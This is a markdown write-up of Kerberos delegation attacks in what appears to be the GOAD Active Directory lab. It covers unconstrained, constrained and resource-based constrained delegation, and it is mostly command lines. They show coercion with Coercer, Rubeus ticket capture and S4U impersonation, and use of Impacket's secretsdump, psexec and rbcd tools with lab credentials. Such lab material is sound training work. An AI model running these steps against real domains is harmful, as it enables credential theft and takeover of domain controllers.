# Delegation Attacks
## Unconstrained Delegation

Enumerate vulnerable computers:

```shell
Get-ADComputer -Filter {TrustedForDelegation -eq $True}
```

![north-unconstrained-delegation-enum](../../images/ad/goad/north-unconstrained-delegation-enum.png)

Since winterfell is vulnerable and the attacker has control on this server, it's possible to complete the attack; the next step is to force another computer (the parent domain controller - kingslanding) to authenticate against the vulnerable host.

Check if kingslanding can be forced to connect to winterfell:

```shell
coercer scan -u robb.stark -p sexywolfy --target-ip 10.1.0.10
```

![north-unconstrained-delegation-scan](../../images/ad/goad/north-unconstrained-delegation-scan.png)

On winterfell, llisten for new tickets in memory with `Rubeus`:

```mimikatz
Rubeus.exe monitor /interval:5 /nowrap
```

![north-unconstrained-delegation-tgt-dump](../../images/ad/goad/north-unconstrained-delegation-tgt-dump.png)

Force kingslanding to connect to winterfell:

```shell
coercer coerce -u robb.stark -p sexywolfy --target-ip 10.1.0.10 --listener-ip 10.1.0.11
```

![north-unconstrained-delegation-force-auth](../../images/ad/goad/north-unconstrained-delegation-force-auth.png)

Convert Base64 ticket to kirbi format to ccache format with Impacket's `ticketConverter`

```shell
base64 -w 0 -d kingslanding.b64 > kingslanding.kirbi
impacket-ticketConverter kingslanding.kirbi kingslanding.ccache
```

Perform a pass-the-ticket attack with Impacket's `secretdump`:

```shell
impacket-secretsdump -k -no-pass SEVENKINGDOMS.LOCAL/'KINGSLANDING$'@KINGSLANDING
```

![north-unconstrained-delegation-pass-the-ticket](../../images/ad/goad/north-unconstrained-delegation-pass-the-ticket.png)

## Constrained Delegation

### Alternative 1

Enumerate users with constrained delegation enabled:

```powershell
Get-ADObject -Filter {msDS-AllowedToDelegateTo -ne "$null"} -Properties msDS-AllowedToDelegateTo | select DistinguishedName, msDS-AllowedToDelegateTo
```

![north-constrained-delegation-enum-alt1](../../images/ad/goad/north-constrained-delegation-enum-alt1.png)

Having `jon.snow` credentials/hash it's possible to abuse constrained delegation to impersonate any user (Administrator) for the SPN `CIFS/winterfell.north.sevenkingdoms.local`

Request TGT for `jon.snow`:

```shell
.\Rubeus.exe asktgt /user:jon.snow /password:iknownothing /domain:north.sevenkingdoms.local /outfile:jon.snow.tgt.kirbi
```

![north-constrained-delegation-tgt-alt1](../../images/ad/goad/north-constrained-delegation-tgt-alt1.png)

Execute S4U2Self followed by a S4U2Proxy to impersonate `Administrator`:

```shell
.\Rubeus.exe s4u /ticket:jon.snow.tgt.kirbi /impersonateuser:administrator /domain:north.sevenkingdoms.local /msdsspn:CIFS/winterfell.north.sevenkingdoms.local /dc:north.sevenkingdoms.local /ptt
```

![north-constrained-delegation-s4u-alt1](../../images/ad/goad/north-constrained-delegation-s4u-alt1.png)

On the attacker machine, convert Base64 ticket to kirbi format to ccache format with Impacket's `ticketConverter`

```shell
base64 -w 0 -d jon.snow.s4u.administrator.b64 > jon.snow.s4u.administrator.kirbi
impacket-ticketConverter jon.snow.s4u.administrator.kirbi jon.snow.s4u.administrator.ccache
```

Run psexec with resulting ticket:

```shell
export KRB5CCNAME=jon.snow.s4uproxy.administrator.ccache
impacket-psexec -no-pass -k winterfell.north.sevenkingdoms.local
```

![north-constrained-delegation-ptt-alt1](../../images/ad/goad/north-constrained-delegation-ptt-alt1.png)

### Alternative 2

Enumerate users with constrained delegation enabled:

```shell
impacket-findDelegation north.sevenkingdoms.local/robb.stark:sexywolfy -target-domain north.s
```

![north-constrained-delegation-enum-alt2](../../images/ad/goad/north-constrained-delegation-enum-alt2.png)

Having `jon.snow` credentials/hash it's possible to abuse constrained delegation to impersonate any user (Administrator) for the SPN `CIFS/winterfell.north.sevenkingdoms.local`

Request TGT for `jon.snow` and execute S4U2Self followed by a S4U2Proxy to impersonate `Administrator`:

```shell
impacket-getST -spn CIFS/winterfell.north.sevenkingdoms.local -impersonate Administrator north.sevenkingdoms.local/jon.snow:iknownothing
```

![north-constrained-delegation-tgt+s4u-alt2](../../images/ad/goad/north-constrained-delegation-tgt%2Bs4u-alt2.png)

Run `psexec` with resulting ticket:

```shell
export KRB5CCNAME=Administrator@CIFS_winterfell.north.sevenkingdoms.local@NORTH.SEVENKINGDOMS.LOCAL.ccache
impacket-psexec -no-pass -k winterfell.north.sevenkingdoms.local
```

![north-constrained-delegation-ptt-alt1](../../images/ad/goad/north-constrained-delegation-ptt-alt1.png)

## Resource-based constrained delegation

Enumerate machine quota on KINGSLANDING.SEVENKINGDOMS.local:

```shell
nxc ldap kingslanding.sevenkingdoms.local -d SEVENKINGDOMS.local -u cersei.lannister -p il0vejaime -M maq
```

![sevenkingdoms-rbcd-quota-enum](../../images/ad/goad/sevenkingdoms-rbcd-quota-enum.png)

Create new computer object and it to the `msDS-AllowedToActOnBehalfOfOtherIdentity` of `KINGSLANDING$`:

```shell
impacket-rbcd -delegate-to 'KINGSLANDING$' -dc-ip 10.1.0.10 -action 'read' SEVENKINGDOMS/cersei.lannister:il0vejaime@kingslanding.sevenkingdoms.local

impacket-addcomputer -computer-name 'rbcdcomputer$' -computer-pass 'password' -dc-host 10.1.0.10 SEVENKINGDOMS/cersei.lannister:il0vejaime

impacket-rbcd -delegate-from 'rbcdcomputer$' -delegate-to 'KINGSLANDING$' -dc-ip 10.1.0.10 -action 'write'  SEVENKINGDOMS/cersei.lannister:il0vejaime

impacket-rbcd -delegate-to 'KINGSLANDING$' -dc-ip 10.1.0.10 -action 'read' SEVENKINGDOMS/cersei.lannister:il0vejaime
```

![sevenkingdoms-rbcd-add-computer](../../images/ad/goad/sevenkingdoms-rbcd-add-computer.png)

Request a  `cifs/kingslanding.sevenkingdoms.local` TGS on behalf of Administrator to `rbcdcomputer$` that will perform `S4U`:

![sevenkingdoms-rbcd-request-tgs](../../images/ad/goad/sevenkingdoms-rbcd-request-tgs.png)

Use the TGS to authenticate as Administrator on `KINGSLANDING`:

![sevenkingdoms-rbcd-ptt|700](../../images/ad/goad/sevenkingdoms-rbcd-ptt.png)
